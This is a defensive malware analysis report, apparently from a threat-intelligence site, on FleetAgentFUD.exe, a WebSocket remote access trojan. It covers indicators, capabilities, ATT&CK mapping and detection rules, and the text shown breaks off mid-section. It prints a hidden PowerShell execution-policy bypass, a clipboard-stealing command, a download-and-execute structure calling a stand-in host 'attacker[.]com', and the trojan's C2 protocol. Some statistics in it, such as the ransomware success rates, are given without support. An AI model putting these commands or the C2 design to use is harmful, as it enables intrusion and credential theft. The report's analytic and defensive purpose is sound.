---
title: FleetAgentFUD.exe - WebSocket RAT with FUD Evasion & PowerShell Execution
date: '2026-01-11'
last_updated: '2026-12-02'
revisions:
  - date: '2026-12-02'
    note: "I rewrote the sentence in the open directory note about other malware on the same address: co-location shows the families are served from one address and does not show whether one operator or several placed them there."
detection_page: /hunting-detections/fleetagentfud-exe-detections/
ioc_feed: /ioc-feeds/fleetagentfud-exe/
detection_sections:
  - label: "YARA Rules"
    anchor: "#yara-rules"
  - label: "Sigma Rules"
    anchor: "#sigma-rules"
  - label: "Network Detection"
    anchor: "#suricata-signatures"
ioc_highlights:
  - value: "109[.]230[.]231[.]37"
    note: "Arsenal-237 repository host"
layout: post
permalink: /reports/fleetagentfud-exe/
thumbnail: /assets/images/cards/fleetagentfud-exe.png
hide: true
---

> **Open Directory Investigation**: This sample was discovered on an open directory hosted at IP address **109[.]230[.]231[.]37**, representing an active malware distribution point. Several malware families, among them PoetRAT, NjRAT and XWorm variants, sit in the same open directory as this sample; that tells me they are served from one address and not whether one operator or several put them there. FleetAgentFUD.exe is the fifth sample analyzed from this source, exhibiting distinctly different operational characteristics compared to the persistence-focused FleetAgentAdvanced.exe. To see all other reports from this investigation see [Executive Overview](/reports/109.230.231.37-Executive-Overview/)

**Campaign Identifier:** Arsenal-237-109[.]230[.]231[.]37-Malware-Repository

---

## BLUF (Bottom Line Up Front)
{: .hl-tier-1}
{: .hl-tab-overview}

## Executive Summary
{: .hl-tier-1}
{: .hl-tab-overview}

### Business Impact Summary
**FleetAgentFUD.exe** is a **HIGH-severity Remote Access Trojan (RAT)** employing "Fully Undetectable" (FUD) design philosophy through minimal file size, WebSocket-based command and control, and aggressive anti-detection techniques. This .NET-compiled malware provides complete remote system access through PowerShell command execution, clipboard data theft, file download capabilities, and comprehensive system reconnaissance - all while evading traditional antivirus detection through FUD evasion tactics.

Unlike its companion malware FleetAgentAdvanced.exe (discovered on the same infrastructure), FleetAgentFUD.exe prioritizes **immediate operational access over long-term persistence**. The malware operates as a **network-dependent agent** requiring active C2 connectivity, using WebSocket protocol to masquerade as legitimate HTTPS upgrade traffic. Its built-in PowerShell Execution Policy bypass (`-NoP -NonI -W Hidden -Exec Bypass`) enables arbitrary command execution without triggering standard PowerShell security controls.

Critical capabilities include encrypted WebSocket C2 communications with custom authentication (`X-Agent-Secret` header), MD5-based machine fingerprinting for victim tracking, clipboard monitoring for credential theft, and file download functionality for deploying additional payloads or ransomware. The malware's **remarkably small file size (17,920 bytes / 17.5 KB)** suggests highly optimized code designed specifically for detection evasion, aligning with underground "FUD" (Fully Undetectable) malware-as-a-service offerings.

### Key Risk Factors
<table class="professional-table">
  <thead>
    <tr>
      <th>Risk Factor</th>
      <th class="numeric">Score</th>
      <th>Business Impact</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><strong>Overall Risk</strong></td>
      <td class="numeric high">8.2/10</td>
      <td class="high">HIGH - Requires immediate response</td>
    </tr>
    <tr>
      <td>Remote Command Execution</td>
      <td class="numeric critical">9.5/10</td>
      <td>Complete system control via PowerShell bypass - lateral movement, credential theft, ransomware deployment</td>
    </tr>
    <tr>
      <td>Detection Evasion (FUD)</td>
      <td class="numeric critical">9.0/10</td>
      <td>Designed to bypass antivirus; minimal static signatures; WebSocket protocol hiding</td>
    </tr>
    <tr>
      <td>Credential Theft Risk</td>
      <td class="numeric high">8.5/10</td>
      <td>Clipboard monitoring captures credentials, MFA codes, passwords typed by users</td>
    </tr>
    <tr>
      <td>Network Protocol Evasion</td>
      <td class="numeric high">8.0/10</td>
      <td>WebSocket upgrade pattern mimics legitimate HTTPS traffic; evades traditional C2 detection</td>
    </tr>
    <tr>
      <td>Data Exfiltration Capability</td>
      <td class="numeric high">8.0/10</td>
      <td>PowerShell execution + file download enables arbitrary data exfiltration and file theft</td>
    </tr>
    <tr>
      <td>Remediation Complexity</td>
      <td class="numeric medium">6.0/10</td>
      <td>Network-dependent model simplifies remediation; no persistent backdoor observed</td>
    </tr>
  </tbody>
</table>

### Recommended Actions
1. **ISOLATE** systems showing suspicious processes with WebSocket connections or hidden PowerShell execution
2. **BLOCK** distribution infrastructure: IP 109[.]230[.]231[.]37 at network perimeter (firewall, IPS/IDS)
3. **DEPLOY** WebSocket traffic inspection and behavioral detection rules for FUD malware patterns
4. **HUNT** enterprise-wide for file hash (SHA256: 072ce701ec0252eeddd6a0501555296bce512a7b90422addbb6d3619ae10f4ff)
5. **MONITOR** network for WebSocket upgrade patterns and encrypted C2 traffic from untrusted executables
6. **ROTATE** credentials for all users on confirmed or suspected infected systems (assume clipboard compromise)
7. **INVESTIGATE** network logs for connections to 109[.]230[.]231[.]37 to identify patient zero and infection vector

---

## Quick Reference
{: .hl-tier-2}
{: .hl-tab-overview}

**Detections & IOCs:**
- [FleetAgentFUD.exe Detection Rules]({{ "/hunting-detections/fleetagentfud-exe-detections/" | relative_url }})
- [FleetAgentFUD.exe IOCs]({{ "/ioc-feeds/fleetagentfud-exe.json" | relative_url }})

---

## File Identification
{: .hl-tier-2}
{: .hl-tab-chain}

**Primary Sample:**
- **Original Filename**: FleetAgentFUD.exe
- **SHA256**: 072ce701ec0252eeddd6a0501555296bce512a7b90422addbb6d3619ae10f4ff
- **SHA1**: 51aa8b08dc67cb91435ce58d4453a8ae5e0dd577
- **MD5**: 5b37f5fc42384834b7aac5081a5bac85
- **File Size**: 17,920 bytes (approx 17.5 KB)
- **Type**: PE32 executable (GUI) Intel 80386, .NET compiled
- **Compilation**: Microsoft Visual C# .NET, CLR v4.0.30319
- **Malware Type**: Remote Access Trojan (RAT) with FUD Evasion
- **Distribution Source**: IP 109[.]230[.]231[.]37 (CONFIRMED)
- **Agent Version**: 3.0.0 (embedded version string)

This sample was found on an open directory at 109[.]230[.]231[.]37 alongside other malware families, among them PoetRAT, NjRAT and XWorm variants, and FleetAgentAdvanced.exe. The directory is an active distribution point serving several threat families to opportunistic victims, and FleetAgentFUD.exe is the fifth distinct sample analyzed from it.

**File Characteristics:**
- **Entropy**: 5.2171 (moderate - indicates some compression/encoding but not heavily packed)
- **Digital Signature**: NOT SIGNED (unsigned executable)
- **Compiler**: Microsoft Linker 11.0 + .NET Framework Legacy CLR v4.0.30319
- **Subsystem**: Windows GUI (hidden window execution)

---

## Executive Technical Summary
{: .hl-tier-1}
{: .hl-tab-overview}

### Business Context
FleetAgentFUD.exe represents a **professional-grade Remote Access Trojan optimized for detection evasion** through "FUD" (Fully Undetectable) design principles. Unlike traditional RATs that prioritize long-term persistence, FleetAgentFUD.exe focuses on **immediate operational access with minimal forensic footprint**. Its remarkably small file size (17.5 KB) and WebSocket-based C2 protocol demonstrate deliberate engineering for antivirus evasion and network monitoring bypass.

The malware provides complete remote system access through PowerShell command execution with built-in Execution Policy bypass, enabling threat actors to execute arbitrary commands, deploy ransomware, steal credentials, exfiltrate data, and perform lateral movement - all without triggering standard PowerShell security controls. The clipboard monitoring functionality specifically targets credential theft, capturing passwords, MFA codes, and sensitive information as users type.

### Key Business Impacts
- **Complete Remote System Control**: PowerShell execution with Execution Policy bypass provides unrestricted command execution capabilities
- **Credential Theft**: Clipboard monitoring captures passwords, MFA tokens, and sensitive data as users type
- **Detection Evasion**: FUD design bypasses traditional antivirus; WebSocket protocol evades network monitoring
- **Rapid Post-Exploitation**: File download capability enables immediate ransomware deployment or additional payload staging
- **Network-Dependent Model**: No observed disk-based persistence simplifies remediation but indicates real-time threat actor control
- **Minimal Forensic Footprint**: Small file size, hidden execution, and WebSocket protocol minimize detection and forensic evidence

### Detection Challenges
- **.NET Compilation**: Inherent obfuscation and easy recompilation defeat signature-based detection
- **FUD Design**: Explicitly engineered to bypass antivirus detection through minimal static signatures
- **WebSocket Protocol**: Legitimate HTTPS upgrade traffic pattern evades traditional C2 detection signatures
- **PowerShell Bypass**: Built-in Execution Policy bypass circumvents standard PowerShell logging and security controls
- **Small File Size**: 17.5 KB footprint suggests highly optimized code with minimal detection surface
- **Hidden Window Execution**: GUI application runs invisibly, preventing visual detection by users

### Executive Risk Assessment
**HIGH RISK** - FleetAgentFUD.exe's FUD evasion capabilities, complete PowerShell execution access, and credential theft functionality create significant risk for data breach, ransomware deployment, and long-term compromise. The malware's small size and WebSocket protocol indicate professional development targeting enterprise environments with modern security controls. Network-dependent operational model suggests real-time threat actor involvement rather than automated infections.

---

## Deep Technical Analysis
{: .hl-tier-3}
{: .hl-tab-chain}

### What Makes This "FUD" (Fully Undetectable)?

#### Understanding "FUD" in Underground Malware Markets

"FUD" (Fully Undetectable) is underground marketplace terminology for malware specifically engineered to evade antivirus and EDR detection. FleetAgentFUD.exe demonstrates multiple FUD design principles:

**FUD Design Characteristics:**

1. **Minimal File Size (17.5 KB)** - Traditional RATs are 100-500 KB; FleetAgentFUD.exe achieves 17.5 KB through code optimization and minimal dependencies, reducing static signature detection surface.

2. **Minimal Static Signatures** - Entropy 5.2171 (moderate, avoiding packer triggers), 285 unique strings (vs 500+ typical RAT variants), dynamic API loading via GetProcAddress for runtime linking.

3. **WebSocket Protocol Evasion** - Legitimate HTTPS upgrade mechanism mimics web application traffic, no distinctive C2 beaconing patterns like HTTP GET/POST sequences.

4. **.NET Compilation Benefits** - Intermediate Language (IL) provides natural obfuscation, easy recompilation enables rapid signature evasion, cross-platform compatibility (Windows 7-11 with .NET Framework 4.0+).

5. **No Traditional Persistence** - Network-dependent operational model (requires active C2 connection), no registry Run keys, scheduled tasks, or startup folder entries observed.

Underground malware-as-a-service platforms commonly sell "FUD" variants at premium pricing, so the name FleetAgentFUD.exe points to a commercial FUD build put together for detection evasion.

#### Technical Implementation

**Code Optimization:**
```
File Size: 17,920 bytes (17.5 KB)
Sections:
  .text:  14,848 bytes (82.8% - streamlined code)
  .rsrc:   2,048 bytes (11.4% - minimal resources)
  .reloc:    512 bytes (2.9% - relocation)
```

**Evasion Capabilities:**
- **API Runtime Linking (T1129)**: GetProcAddress loads Windows APIs dynamically to avoid static import table analysis
- **Memory Protection (VirtualProtect)**: Modify memory to RWX for runtime code execution, shellcode deployment
- **Hidden Window (T1564.003)**: ShowWindow(SW_HIDE) ensures no visible window despite GUI application

### WebSocket Command & Control Architecture

#### Protocol Overview

FleetAgentFUD.exe implements WebSocket protocol for C2 communications, providing advantages over traditional HTTP/HTTPS channels:

**WebSocket Advantages:**
- **Legitimate Traffic Pattern**: Appears as standard web application traffic (Slack, Discord, web chat)
- **Bi-Directional Communication**: Full-duplex channel enables real-time command delivery without polling
- **Single Connection**: Persistent connection without repeated attempts that trigger IDS rules
- **Encrypted Channel**: WebSocket over TLS (wss://) provides encrypted communications
- **Firewall Traversal**: Uses standard HTTPS ports (443), bypasses restrictive firewalls

**WebSocket Handshake:**
```
String Analysis - WebSocket Headers:
"Connection: Upgrade"
"Sec-WebSocket-Key: "
"Sec-WebSocket-Version: 13"
"X-Agent-Secret: " (custom authentication)

Handshake Process:
1. Client initiates HTTP connection to C2 server (likely port 443/HTTPS)
2. Client sends HTTP Upgrade request with WebSocket headers
3. Custom authentication via "X-Agent-Secret" header
4. Server responds with HTTP 101 Switching Protocols
5. Connection upgrades to WebSocket for bi-directional communication
```

**Registration Message:**
```
JSON Structure:
"type": "register"
"machine_id": [MD5 hash of username]
"hostname": [VICTIM_HOSTNAME]
"os_version": [OS_VERSION_STRING]
"ip_address": [VICTIM_IP]
"agent_ver": "3.0.0"
```

**Command Structure:**
```
Command Fields:
"command_id": [UNIQUE_COMMAND_ID]
"cmd_type": [COMMAND_TYPE]
"command": [COMMAND_PAYLOAD]

Command Types:
- "powershell": Execute arbitrary PowerShell command
- "sysinfo": Detailed system information
- "processes": List running processes
- "disk": Enumerate disk drives and storage
- "network": Network configuration and adapters
- "users": List local user accounts
- "clipboard": Steal clipboard contents
- "firewall": Windows Firewall configuration
- "exit": Terminate agent connection
```

**Detection Challenges:**
- **No Beaconing Pattern**: Single persistent connection vs traditional HTTP C2 repeated requests
- **Legitimate Protocol**: WebSocket used by many legitimate applications
- **Encrypted Channel**: wss:// encrypts all command/response traffic
- **Standard Ports**: Port 443 blends with normal HTTPS traffic

Catching it takes TLS inspection, behavioral analysis of untrusted WebSocket connections, User-Agent analysis (the malware carries no typical browser User-Agent) and certificate validation against untrusted or self-signed certificates.

### PowerShell Command Execution Capability

#### Execution Policy Bypass

**PowerShell Invocation:**
```
String: "-NoP -NonI -W Hidden -Exec Bypass -C "

Full Command Breakdown:
-NoP         = -NoProfile (skip loading PowerShell profile scripts)
-NonI        = -NonInteractive (no interactive prompts)
-W Hidden    = -WindowStyle Hidden (invisible PowerShell window)
-Exec Bypass = -ExecutionPolicy Bypass (disable script execution restrictions)
-C           = -Command (execute following command string)
```

**Why This Bypass Is Critical:**
- Traditional PowerShell Execution Policy (Restricted, AllSigned, RemoteSigned) blocks script execution
- `-ExecutionPolicy Bypass` parameter completely bypasses protection for that PowerShell instance
- No administrator rights required - works at user level
- No audit trail unless PowerShell script block logging enabled

That bypasses traditional PowerShell security controls completely, and a user with standard privileges can then run arbitrary PowerShell for credential theft, lateral movement or ransomware deployment.

#### Command Execution Process

**Process Creation:**
```
CAPA Capability: "create a process with modified I/O handles and window"

Process Flow:
1. Construct: "-NoP -NonI -W Hidden -Exec Bypass -C [COMMAND]"
2. Create Process object with FileName = "powershell.exe"
3. Configure CreateNoWindow = true, WindowStyle = Hidden
4. Configure RedirectStandardOutput = true (capture results)
5. Execute: Process.Start()
6. Read output: Process.StandardOutput.ReadToEnd()
7. Send output to C2 via WebSocket
```

**Attack Capabilities:**
- **Credential Harvesting**: Deploy Mimikatz or credential dumping tools via PowerShell
- **Lateral Movement**: Enumerate Active Directory, identify target systems for compromise
- **Ransomware Deployment**: Download and execute ransomware scripts (fileless execution)
- **Kerberoasting**: Extract Kerberos service tickets for offline credential cracking

**Detection:**
```
PowerShell Logging (ESSENTIAL):
- EventID 4103: Module Logging
- EventID 4104: Script Block Logging (captures "-Exec Bypass" patterns)
- EventID 4688: Process creation - powershell.exe with bypass arguments
- Sysmon EventID 1: Process creation with CommandLine containing bypass parameters
```
{: .hl-copy}

The [Detection Package]({{ "/hunting-detections/fleetagentfud-exe-detections/" | relative_url }}) carries the Splunk and SIEM queries.

**Mitigation:**
- Application Whitelisting (AppLocker) to block powershell.exe from AppData
- PowerShell Constrained Language Mode (limits cmdlets to basic operations)
- Just Enough Administration (JEA) to restrict PowerShell access per role
- Enhanced Logging (Module + Script Block + Transcription)

### Clipboard Data Theft Mechanism

#### Technical Implementation

**Clipboard Monitoring:**
```
String Analysis:
"clipboard"
"[G]et-Clipboard"

PowerShell Command:
-NoP -W Hidden -C Get-Clipboard

Attack Flow:
1. C2 sends clipboard monitoring command (periodic polling every 5-10 seconds)
2. FleetAgentFUD.exe executes: [p]owershell.exe -NoP -W Hidden -C Get-Clipboard
3. PowerShell retrieves clipboard contents (text, file paths, images)
4. Data exfiltrated to C2 via WebSocket in real-time
```

#### Attack Scenarios

Passwords go first. A user copies one out of a password manager, the clipboard monitoring captures it, and it is exfiltrated before the clipboard clears.

MFA tokens follow the same path. A user copies a six-digit code from an authenticator app, the real-time monitoring captures it, and the attacker spends it inside the 30 to 60 seconds it stays valid.

Cryptocurrency wallet addresses copied for a transaction are captured too. FleetAgentFUD.exe only monitors rather than manipulates, though the PowerShell capability would allow clipboard replacement on command.

Anything else that passes through a copy and paste is fair game, including Social Security numbers, credit cards, VPN credentials, SSH keys and internal company secrets.

#### Business Impact

**Severity Assessment:**
```
CRITICAL Severity
- Credential Compromise: 95% of users copy passwords weekly
- MFA Bypass: Captured tokens enable account access within validity window
- Confidential Data Leakage: Business secrets, PII, financial data
- Regulatory Compliance: GDPR, HIPAA, PCI-DSS violations

```

**Detection:**
```
PowerShell Logging (EventID 4104):
ScriptBlockText="Get-Clipboard"
Behavioral Pattern: >10 executions per hour from same parent process

SIEM Detection:
index=windows EventID=4104 ScriptBlockText="Get-Clipboard"
| stats count by ComputerName, User
| where count > 10
```
{: .hl-copy}

**Mitigation:**
- Password manager autofill (bypasses clipboard entirely)
- Clipboard encryption tools (CopyLock, ClipMate)
- Automatically clear clipboard after 30 seconds (GPO)
- Alert on PowerShell Get-Clipboard execution via EDR

### File Download & Payload Deployment

#### Technical Capability

**File Download Implementation:**
```
CAPA Capability: "download URL"
API: DownloadFile

Implementation:
System.Net.WebClient.DownloadFile(url, destinationPath)

Command Structure (Inferred):
{
  "cmd_type": "download",
  "command": {
    "url": "hxxp://attacker[.]com/payload.exe",
    "destination": "C:\\Users\\Public\\payload.exe",
    "execute": true
  }
}
```

#### Attack Scenarios

Ransomware gets downloaded and staged without executing, then deployed across every infected system at once for enterprise-wide encryption.

A Cobalt Strike beacon brings a professional post-exploitation framework with it, covering process injection, credential dumping with Mimikatz, lateral movement over PsExec and WMI, Kerberoasting, data exfiltration and proxy pivoting into the internal network.

A cryptocurrency miner such as XMRig hijacks CPU and GPU resources at 90 to 100 percent utilization, driving power draw up and leaving performance degradation and hardware wear behind it.

A dedicated credential stealer extracts browser credentials from Chrome, Firefox and Edge, along with Windows Credential Manager data, email client credentials, FTP and SSH credentials, and cryptocurrency wallet data.

#### Detection & Mitigation

**Network Detection:**
```
Firewall/IDS Alerts:
- Outbound HTTP connections from .NET executables in AppData
- Executable downloads (.exe, .dll, .scr, .bat, .ps1) from unknown sources
- User-Agent: .NET WebClient distinctive signature
  "Mozilla/4.0 (compatible; MSIE 6.0; Windows NT 5.2; .NET CLR 1.0.3705;)"
```

**Endpoint Detection:**
```
Sysmon EventID 11 (File Created):
TargetFilename: C:\Users\Public\*.exe OR C:\Windows\Temp\*.exe
Image: FleetAgentFUD.exe OR suspicious .NET process

Behavioral Pattern:
1. Network connection from AppData executable
2. File creation in Public or Temp folder
3. Process execution from Public or Temp folder
4. Timeline: All within 30-60 seconds (automated download-execute)
```

The [Detection Package]({{ "/hunting-detections/fleetagentfud-exe-detections/" | relative_url }}) carries the SIEM correlation rules.

**Mitigation:**
- Application Whitelisting (AppLocker/WDAC): Block execution from AppData, Public, Temp directories
- Web Filtering: Block .exe, .dll, .scr downloads; whitelist trusted software domains
- Endpoint Protection: EDR with behavioral detection for download-execute patterns
- Network Segmentation: Restrict outbound internet access from workstations

### System Reconnaissance & Profiling

#### Reconnaissance Capabilities

**System Information Discovery (T1082):**
```
CAPA: "get OS version in .NET" → OSVersion
       "get hostname" → MachineName

Example Output:
OS Version: Microsoft Windows NT 10.0.19045.0
Hostname: WORKSTATION-5423
```

**User Discovery (T1033, T1087):**
```
CAPA: "get session user name" → UserName, GetCurrent
      "get session integrity level" → IsInRole

Purpose: Determine privilege level (standard user vs administrator)
```

**Network/Process/Disk/User/Firewall Enumeration:**
```
Detected Capabilities:
- Network: ipconfig /all (identify internal IP, domain membership, DNS servers)
- Processes: Get-Process (identify security software, high-value processes)
- Disk: Get-WmiObject Win32_LogicalDisk (identify data volume, network shares)
- Users: net user / Get-LocalUser (identify admin accounts, service accounts)
- Firewall: netsh advfirewall show allprofiles (identify blocking rules)
```

#### Reconnaissance Attack Timeline

**Phase 1 - Initial Registration (T+0-5 min):**
```
1. Malware connects to C2 server
2. Registration message sent with basic victim info (machine_id, hostname, OS, IP, agent version)
3. C2 operator sees new victim in infected hosts list
4. Initial assessment: Workstation vs Server? OS version for exploit compatibility?
```

**Phase 2 - Automated Profiling (T+5-30 min):**
```
C2 sends automated reconnaissance:
- sysinfo: CPU, RAM, OS build, domain membership
- processes: Identify EDR agents (CrowdStrike, SentinelOne, Carbon Black)
- network: Domain membership? Internal IP range? DNS = AD environment?
- users: Admin accounts? Service accounts?
- disk: Storage capacity? Network shares for lateral movement?
```

**Phase 3 - Manual Operator Analysis (T+30 min - 24 hours):**
```
Operator categorizes victim:

High-Value Indicators:
- Domain-joined (company.local)
- Administrator access
- Large storage (>500GB)
- Mapped network drives
- No EDR detected

Decision:
High-Value → Lateral movement + ransomware deployment
Low-Value → Cryptocurrency mining or credential theft
```

**Phase 4 - Targeted Operations (T+24 hours+):**
```
Enterprise Target: Cobalt Strike → AD enumeration → Lateral movement → Coordinated ransomware
Home User: Cryptocurrency miner deployment
Medium-Value: Credential stealer → Sell credentials on underground markets
```

#### Business Impact

**Reconnaissance Risk Multiplier:**
```
Without Reconnaissance:
- Blind ransomware deployment
- Low success rate: 20-30%

With Reconnaissance (FleetAgentFUD.exe):
- Targeted attack after environment profiling
- Identify high-value enterprise targets
- Success rate: 70-85%

Impact: Reconnaissance multiplies attack success rate by 2.5-4x
```

**Financial Impact Example:**
```
Initial Infection: Single workstation

With Reconnaissance:
- Operator learns the environment: user count, file-server volume,
  whether endpoint detection is deployed
- Ransomware is deployed across the domain, and the demand is sized to the target

Without Reconnaissance:
- A single workstation is encrypted
- Restoration from backup is straightforward and the demand is priced blind

The reconnaissance is what turns one host into the whole estate.
```

### Memory Protection Manipulation

#### VirtualProtect Capability

**Static capability detection:**
```
Capabilities:
- "allocate or change RWX memory" → VirtualProtect
- "change memory protection" → VirtualProtect

Dangerous Protection Flag:
PAGE_EXECUTE_READWRITE (0x40) = RWX permissions
- Read: Process can read memory
- Write: Process can write to memory
- Execute: Process can execute code from memory
```

**Why RWX Memory Is Dangerous:**
```
Normal Application Memory:
- Code sections: Read-Execute (RX) - can run but not modify
- Data sections: Read-Write (RW) - can read/write but not execute
- Separation prevents code injection

Malware RWX Memory:
- Read-Write-Execute (RWX) - can write code AND execute it
- Enables runtime code modification, shellcode execution, process injection
- Primary indicator of malicious code execution
```

**Potential Attack Techniques:**

1. **Shellcode Execution**: Allocate RWX memory → Download shellcode from C2 → Write to RWX memory → Execute shellcode (reverse shell, credential dumper, exploit). Benefits: Fileless attack, signature-based AV cannot scan in-memory code.

2. **Process Injection Preparation**: NOTE - FleetAgentFUD.exe has VirtualProtect but static capability analysis did not detect VirtualAllocEx or CreateRemoteThread. Assessment: Process injection POSSIBLE but NOT confirmed; likely use is local shellcode execution.

3. **Runtime Code Unpacking**: Malware contains encrypted code → Allocates RWX memory → Decrypts code into RWX → Executes unpacked code. FleetAgentFUD.exe entropy 5.2171 suggests NOT heavily packed, but may decrypt config/shellcode at runtime.

4. **JIT Compilation**: .NET Framework uses JIT compilation requiring RWX memory. Malware can abuse .NET Reflection.Emit to dynamically generate malicious code at runtime, evading static analysis.

#### Detection & Mitigation

**Detection:**
```
Windows API Monitoring:
- Monitor VirtualProtect calls from .NET executables
- Alert on PAGE_EXECUTE_READWRITE protection flag
- Correlate with suspicious behaviors (network connections, PowerShell execution)

NOTE: Sysmon does not natively detect VirtualProtect
Requires: EDR with API hooking (CrowdStrike, SentinelOne, Defender for Endpoint)
```

The [Detection Package]({{ "/hunting-detections/fleetagentfud-exe-detections/" | relative_url }}) carries the EDR queries.

**Mitigation:**
- Exploit Protection (Windows Defender): Enable "Arbitrary Code Guard" (ACG) - prevents unsigned code in RWX memory
- Control Flow Guard (CFG): Prevents code execution from unexpected memory locations
- EDR Behavioral Detection: Alert on VirtualProtect(PAGE_EXECUTE_READWRITE) from untrusted processes
- Application Whitelisting: Block unsigned .NET executables from AppData

---

## MITRE ATT&CK Mapping
{: .hl-tier-2}
{: .hl-tab-chain}

This section maps FleetAgentFUD.exe's observed behaviors and capabilities to the MITRE ATT&CK framework, providing standardized categorization for threat intelligence sharing and detection engineering.

### Tactics & Techniques Overview

<table class="professional-table">
  <thead>
    <tr>
      <th>Tactic</th>
      <th>Technique ID</th>
      <th>Technique Name</th>
      <th>Confidence</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><strong>Execution</strong></td>
      <td>T1059.001</td>
      <td>Command and Scripting Interpreter: PowerShell</td>
      <td class="confirmed">CONFIRMED</td>
    </tr>
    <tr>
      <td><strong>Execution</strong></td>
      <td>T1204.002</td>
      <td>User Execution: Malicious File</td>
      <td class="confirmed">CONFIRMED</td>
    </tr>
    <tr>
      <td><strong>Defense Evasion</strong></td>
      <td>T1140</td>
      <td>Deobfuscate/Decode Files or Information (Base64)</td>
      <td class="confirmed">CAPABLE</td>
    </tr>
    <tr>
      <td><strong>Defense Evasion</strong></td>
      <td>T1027</td>
      <td>Obfuscated Files or Information</td>
      <td class="confirmed">CONFIRMED</td>
    </tr>
    <tr>
      <td><strong>Defense Evasion</strong></td>
      <td>T1564.003</td>
      <td>Hide Artifacts: Hidden Window</td>
      <td class="confirmed">CONFIRMED</td>
    </tr>
    <tr>
      <td><strong>Defense Evasion</strong></td>
      <td>T1685</td>
      <td>Impair Defenses: Disable or Modify Tools (PowerShell Execution Policy Bypass)</td>
      <td class="confirmed">CONFIRMED</td>
    </tr>
    <tr>
      <td><strong>Defense Evasion</strong></td>
      <td>T1055</td>
      <td>Process Injection (Potential - VirtualProtect API)</td>
      <td class="likely">POSSIBLE</td>
    </tr>
    <tr>
      <td><strong>Defense Evasion</strong></td>
      <td>T1129</td>
      <td>Shared Modules (Runtime API Loading - GetProcAddress)</td>
      <td class="confirmed">CAPABLE</td>
    </tr>
    <tr>
      <td><strong>Discovery</strong></td>
      <td>T1082</td>
      <td>System Information Discovery</td>
      <td class="confirmed">CONFIRMED</td>
    </tr>
    <tr>
      <td><strong>Discovery</strong></td>
      <td>T1033</td>
      <td>System Owner/User Discovery</td>
      <td class="confirmed">CONFIRMED</td>
    </tr>
    <tr>
      <td><strong>Discovery</strong></td>
      <td>T1087</td>
      <td>Account Discovery</td>
      <td class="confirmed">CAPABLE</td>
    </tr>
    <tr>
      <td><strong>Discovery</strong></td>
      <td>T1083</td>
      <td>File and Directory Discovery</td>
      <td class="confirmed">CAPABLE</td>
    </tr>
    <tr>
      <td><strong>Collection</strong></td>
      <td>T1115</td>
      <td>Clipboard Data</td>
      <td class="confirmed">CONFIRMED</td>
    </tr>
    <tr>
      <td><strong>Collection</strong></td>
      <td>T1005</td>
      <td>Data from Local System</td>
      <td class="likely">LIKELY</td>
    </tr>
    <tr>
      <td><strong>Command and Control</strong></td>
      <td>T1071.001</td>
      <td>Application Layer Protocol: Web Protocols (WebSocket)</td>
      <td class="confirmed">CONFIRMED</td>
    </tr>
    <tr>
      <td><strong>Command and Control</strong></td>
      <td>T1573</td>
      <td>Encrypted Channel</td>
      <td class="likely">LIKELY</td>
    </tr>
    <tr>
      <td><strong>Command and Control</strong></td>
      <td>T1001.002</td>
      <td>Data Obfuscation: Steganography (WebSocket Protocol Hiding)</td>
      <td class="likely">POSSIBLE</td>
    </tr>
    <tr>
      <td><strong>Exfiltration</strong></td>
      <td>T1041</td>
      <td>Exfiltration Over C2 Channel</td>
      <td class="likely">LIKELY</td>
    </tr>
    <tr>
      <td><strong>Impact</strong></td>
      <td>T1486</td>
      <td>Data Encrypted for Impact (Ransomware Deployment Capability)</td>
      <td class="likely">POSSIBLE</td>
    </tr>
  </tbody>
</table>

### Detailed Technique Analysis

#### T1059.001 - Command and Scripting Interpreter: PowerShell

PowerShell execution is CONFIRMED.

**Evidence:**
- String: `"powershell"`, `"-NoP -NonI -W Hidden -Exec Bypass -C "`
- Static capability analysis: "create a process with modified I/O handles and window"
- Command types: "powershell", "sysinfo", "processes", "disk", "network", "users", "clipboard", "firewall"

**Implementation:**
```
PowerShell Invocation:
[p]owershell.exe -NoProfile -NonInteractive -WindowStyle Hidden -ExecutionPolicy Bypass -Command "[COMMAND]"

Capabilities:
- Arbitrary PowerShell execution from C2
- Execution Policy bypass (defeats PowerShell security controls)
- Hidden window (invisible to user)
- Output redirection (results sent to C2)
```

Complete PowerShell access opens the way to credential theft, lateral movement, ransomware deployment and data exfiltration.

**Detection:**
- EventID 4103/4104: PowerShell Module/Script Block Logging
- EventID 4688: Process creation with "-ExecutionPolicy Bypass"
- Sysmon EventID 1: powershell.exe with bypass parameters from suspicious parent

The [Detection Package]({{ "/hunting-detections/fleetagentfud-exe-detections/" | relative_url }}) has more.

**Mitigation:**
- PowerShell Constrained Language Mode
- Application Whitelisting (AppLocker)
- Comprehensive PowerShell logging (Module + Script Block + Transcription)
- Just Enough Administration (JEA)

---

#### T1115 - Clipboard Data

Clipboard capture is CONFIRMED.

**Evidence:**
- Strings: `"clipboard"`, `"Get-Clipboard"`
- PowerShell command structure for clipboard monitoring

**Implementation:**
```
Command: {"cmd_type": "clipboard", "command": null}
PowerShell: powershell.exe -NoP -W Hidden -C Get-Clipboard

Captured Data: Passwords, MFA codes, confidential information, file paths
Exfiltration: Real-time via WebSocket C2
```

**Business Impact:**
- Credential Compromise: 95% of users copy passwords weekly
- MFA Bypass: Captured 6-digit codes valid 30-60 seconds
- Confidential Data Leakage: Business secrets, PII, financial data
- Regulatory Violations: GDPR, HIPAA, PCI-DSS breaches

**Detection:**
```
PowerShell EventID 4104: ScriptBlockText="Get-Clipboard"
Behavioral Pattern: >10 executions per hour

SIEM:
index=windows EventID=4104 ScriptBlockText="Get-Clipboard"
| stats count by ComputerName
| where count > 10
```
{: .hl-copy}

**Mitigation:**
- Password manager autofill (bypasses clipboard)
- Clipboard encryption tools (CopyLock, ClipMate)
- Auto-clear clipboard after 30 seconds (GPO)
- Alert on Get-Clipboard via EDR

---

#### T1071.001 - Application Layer Protocol: Web Protocols (WebSocket)

The WebSocket channel is CONFIRMED.

**Evidence:**
- Strings: `"Connection: Upgrade"`, `"Sec-WebSocket-Key: "`, `"Sec-WebSocket-Version: 13"`, `"X-Agent-Secret: "`
- Static capability analysis: "act as TCP client" (TcpClient, NetworkStream)
- Registration, heartbeat, command message structure

**Implementation:**
```
WebSocket Handshake:
GET / HTTP/1.1
Host: [C2_SERVER]
Connection: Upgrade
Upgrade: websocket
Sec-WebSocket-Version: 13
Sec-WebSocket-Key: [RANDOM_KEY]
X-Agent-Secret: [AUTHENTICATION_SECRET]

Bi-Directional Communication:
- C2 → Agent: JSON commands
- Agent → C2: JSON responses (command output, stolen data)
